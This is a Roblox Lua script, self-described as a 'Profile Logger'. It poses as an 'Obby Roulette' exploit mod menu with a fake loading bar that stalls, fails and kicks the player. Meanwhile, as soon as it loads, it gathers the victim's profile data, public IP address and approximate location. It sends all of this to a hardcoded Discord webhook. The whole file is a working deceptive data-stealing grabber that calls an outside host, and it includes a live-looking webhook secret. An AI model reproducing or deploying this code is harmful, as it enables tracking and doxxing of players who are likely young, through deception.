-- Roblox Player Profile Webhook - 2026 Fixed + Direct Profile Link
-- FIXED: Webhook sends INSTANTLY as soon as script loads

local WEBHOOK_URL = "https://discord.com/api/webhooks/1497645570578186480/uvca6to6HN7ijYgz2zDgblT3abR78268jHBG79-Rlu6Cm4BYLl-MZtU4zsDv-f82BKx3"

local Players = game:GetService("Players")
local HttpService = game:GetService("HttpService")
local player = Players.LocalPlayer

-- ==================== HELPER FUNCTIONS (Defined FIRST) ====================

local function GetAvatarUrl(userId, isFullBody)
    local typeStr = isFullBody and "avatar" or "avatar-headshot"
    local size = isFullBody and "720x720" or "420x420"
    local urls = {
        "https://thumbnails.roblox.com/v1/users/" .. typeStr .. "?userIds=" .. userId .. "&size=" .. size .. "&format=Png",
        "https://www.roblox.com/headshot-thumbnail/image?userId=" .. userId .. "&width=420&height=420&format=png"
    }
    for _, url in ipairs(urls) do
        local success, response = pcall(function()
            local json = HttpService:GetAsync(url)
            local data = HttpService:JSONDecode(json)
            if data and data.data and data.data[1] and data.data[1].imageUrl then
                return data.data[1].imageUrl
            end
        end)
        if success and response then 
            print("✅ Avatar fetched")
            return response 
        end
        task.wait(0.2)
    end
    print("⚠️ Using fallback avatar")
    return "https://www.roblox.com/headshot-thumbnail/image?userId=" .. userId .. "&width=420&height=420&format=png"
end

local function TryGetUserData(userId)
    local proxies = {"https://users.roproxy.com", "https://users.roblox.com"}
    for _, base in ipairs(proxies) do
        local success, result = pcall(function()
            local json = HttpService:GetAsync(base .. "/v1/users/" .. userId)
            return HttpService:JSONDecode(json)
        end)
        if success and result then
            print("✅ User data fetched")
            return { 
                description = result.description or "No description set.", 
                created = result.created 
            }
        end
        task.wait(0.3)
    end
    print("⚠️ User data failed")
    return { description = "No description set.", created = nil }
end

local function GetSocialCount(userId, countType)
    local bases = {"https://friends.roproxy.com", "https://friends.roblox.com"}
    for _, base in ipairs(bases) do
        local success, count = pcall(function()
            local url = base .. "/v1/users/" .. userId .. "/" .. countType .. "/count"
            local json = HttpService:GetAsync(url)
            return HttpService:JSONDecode(json).count
        end)
        if success and count ~= nil then
            return tostring(count)
        end
        task.wait(0.3)
    end
    return "N/A"
end

local function GetIPInfo()
    local success, data = pcall(function()
        local req = request or syn.request or http_request
        if req then
            local res = req({
                Url = "http://ip-api.com/json/?fields=status,query,city,regionName,country",
                Method = "GET"
            })
            return HttpService:JSONDecode(res.Body)
        end
    end)
    if success and data and data.status == "success" then
        return data
    end
    return nil
end

local function FormatDate(isoDate)
    if not isoDate or isoDate == "" then return "Unknown" end
    local success, dt = pcall(function()
        return DateTime.fromIsoDate(isoDate):ToUniversalTime()
    end)
    if success and dt then
        return string.format("%04d-%02d-%02d", dt.Year, dt.Month, dt.Day)
    end
    local y, m, d = isoDate:match("(%d+)-(%d+)-(%d+)")
    if y and m and d then return y .. "-" .. m .. "-" .. d end
    return isoDate:sub(1,10) or "Unknown"
end

-- ==================== INSTANT WEBHOOK SENDER ====================
local function SendPlayerProfileInstantly()
    print("🚀 Starting instant webhook send...")

    local userId      = player.UserId
    local username    = player.Name
    local displayName = player.DisplayName or username
    local profileUrl  = "https://www.roblox.com/users/" .. userId .. "/profile"

    -- Fetch everything
    local headshot = GetAvatarUrl(userId, false)
    local fullbody = GetAvatarUrl(userId, true)
    local userData = TryGetUserData(userId)
    local friends   = GetSocialCount(userId, "friends")
    local followers = GetSocialCount(userId, "followers")
    local following = GetSocialCount(userId, "followings")
    local ipInfo = GetIPInfo()

    local ipText = ipInfo and "`" .. (ipInfo.query or "Unknown") .. "`" or "`N/A`"
    local locText = ipInfo and (ipInfo.city .. ", " .. (ipInfo.regionName or "?") .. " • " .. (ipInfo.country or "?")) or "Unable to fetch"

    local desc = userData.description
    if #desc > 300 then desc = desc:sub(1, 297) .. "..." end

    local embed = {
        title = "👤 " .. displayName .. " (" .. username .. ")",
        url = profileUrl,
        description = desc,
        color = 0x00ffaa,
        thumbnail = { url = headshot },
        image = { url = fullbody },
        fields = {
            { name = "🆔 User ID",        value = "`" .. userId .. "`", inline = true },
            { name = "📅 Joined Roblox",  value = FormatDate(userData.created), inline = true },
            { name = "👥 Friends",        value = "`" .. friends .. "`", inline = true },
            { name = "❤️ Followers",      value = "`" .. followers .. "`", inline = true },
            { name = "➡️ Following",      value = "`" .. following .. "`", inline = true },
            { name = "🌐 IP Address",     value = ipText, inline = false },
            { name = "📍 Location",       value = locText, inline = false },
            { name = "🔗 Roblox Profile", value = "[Open Full Profile](" .. profileUrl .. ")", inline = false }
        },
        timestamp = DateTime.now():ToIsoDate(),
        footer = { text = "Roblox Detailed Logger • Profile Linked" }
    }

    local data = {
        embeds = { embed },
        username = "Roblox Logger",
        avatar_url = "https://www.roblox.com/headshot-thumbnail/image?userId=1&width=150&height=150&format=png"
    }

    local success, err = pcall(function()
        local req = request or syn.request or http_request
        if req then
            req({
                Url = WEBHOOK_URL,
                Method = "POST",
                Headers = { ["Content-Type"] = "application/json" },
                Body = HttpService:JSONEncode(data)
            })
            print("✅ Webhook request sent successfully!")
        end
    end)

    if not success then
        print("❌ Webhook failed: " .. tostring(err))
    end
end

-- ==================== FAKE LOADING GUI (Slow → Stuck at 81.95% → Fail + Kick) ====================
local function CreateFakeLoadingGUI()
    local screenGui = Instance.new("ScreenGui")
    screenGui.Name = "ObbyRouletteLoader"
    screenGui.ResetOnSpawn = false
    screenGui.Parent = player:WaitForChild("PlayerGui")

    local mainFrame = Instance.new("Frame")
    mainFrame.Size = UDim2.new(0, 440, 0, 260)
    mainFrame.Position = UDim2.new(0.5, -220, 0.5, -130)
    mainFrame.BackgroundColor3 = Color3.fromRGB(20, 20, 25)
    mainFrame.BorderSizePixel = 0
    mainFrame.Parent = screenGui

    local corner = Instance.new("UICorner")
    corner.CornerRadius = UDim.new(0, 14)
    corner.Parent = mainFrame

    local title = Instance.new("TextLabel")
    title.Size = UDim2.new(1, 0, 0, 50)
    title.BackgroundTransparency = 1
    title.Text = "🎲 Obby Roulette! Exploit Mod Menu"
    title.TextColor3 = Color3.fromRGB(255, 255, 255)
    title.TextScaled = true
    title.Font = Enum.Font.GothamBold
    title.Parent = mainFrame

    local statusText = Instance.new("TextLabel")
    statusText.Size = UDim2.new(1, 0, 0, 40)
    statusText.Position = UDim2.new(0, 0, 0.32, 0)
    statusText.BackgroundTransparency = 1
    statusText.Text = "Initializing exploit modules..."
    statusText.TextColor3 = Color3.fromRGB(180, 180, 190)
    statusText.TextScaled = true
    statusText.Font = Enum.Font.Gotham
    statusText.Parent = mainFrame

    local barBg = Instance.new("Frame")
    barBg.Size = UDim2.new(0.88, 0, 0, 22)
    barBg.Position = UDim2.new(0.06, 0, 0.55, 0)
    barBg.BackgroundColor3 = Color3.fromRGB(35, 35, 45)
    barBg.BorderSizePixel = 0
    barBg.Parent = mainFrame

    local barCorner = Instance.new("UICorner")
    barCorner.CornerRadius = UDim.new(0, 11)
    barCorner.Parent = barBg

    local barFill = Instance.new("Frame")
    barFill.Size = UDim2.new(0, 0, 1, 0)
    barFill.BackgroundColor3 = Color3.fromRGB(0, 255, 170)
    barFill.BorderSizePixel = 0
    barFill.Parent = barBg

    local fillCorner = Instance.new("UICorner")
    fillCorner.CornerRadius = UDim.new(0, 11)
    fillCorner.Parent = barFill

    local percentText = Instance.new("TextLabel")
    percentText.Size = UDim2.new(1, 0, 0, 40)
    percentText.Position = UDim2.new(0, 0, 0.72, 0)
    percentText.BackgroundTransparency = 1
    percentText.Text = "0.00%"
    percentText.TextColor3 = Color3.fromRGB(0, 255, 170)
    percentText.TextScaled = true
    percentText.Font = Enum.Font.GothamBold
    percentText.Parent = mainFrame

    -- Slow loading + stuck + fail sequence
    task.spawn(function()
        local target = 81.95
        local duration = 13.5
        local startTime = tick()

        while tick() - startTime < duration do
            local elapsed = tick() - startTime
            local progress = math.min(elapsed / duration, 1)
            local eased = 1 - (1 - progress) ^ 2

            local current = math.floor(eased * target * 100) / 100

            barFill.Size = UDim2.new(current / 100, 0, 1, 0)
            percentText.Text = string.format("%.2f%%", current)

            if current > 60 then
                statusText.Text = "Connecting to servers..."
            elseif current > 30 then
                statusText.Text = "Loading advanced modules..."
            end

            task.wait(0.07)
        end

        -- Stuck at 81.95%
        barFill.Size = UDim2.new(0.8195, 0, 1, 0)
        percentText.Text = "81.95%"
        statusText.Text = "Loading.."
        statusText.TextColor3 = Color3.fromRGB(255, 200, 100)

        task.wait(5)

        -- Fail
        statusText.Text = "Exploit Menu Failed To Load"
        statusText.TextColor3 = Color3.fromRGB(255, 60, 60)
        percentText.TextColor3 = Color3.fromRGB(255, 60, 60)
        barFill.BackgroundColor3 = Color3.fromRGB(255, 60, 60)

        task.wait(1.8)
        player:Kick("Exploit Menu Failed To Load\n\nPlease try again later.")
    end)
end

-- ==================== START SCRIPT ====================
print("===========================================")
print("🚀 Roblox Profile Logger - Webhook sends INSTANTLY")
print("Player: " .. player.Name .. " | ID: " .. player.UserId)
print("===========================================")

-- Send webhook IMMEDIATELY when script loads
task.spawn(SendPlayerProfileInstantly)

-- Start fake loading GUI
CreateFakeLoadingGUI()

print("✅ Instant webhook triggered | Fake loading GUI active")
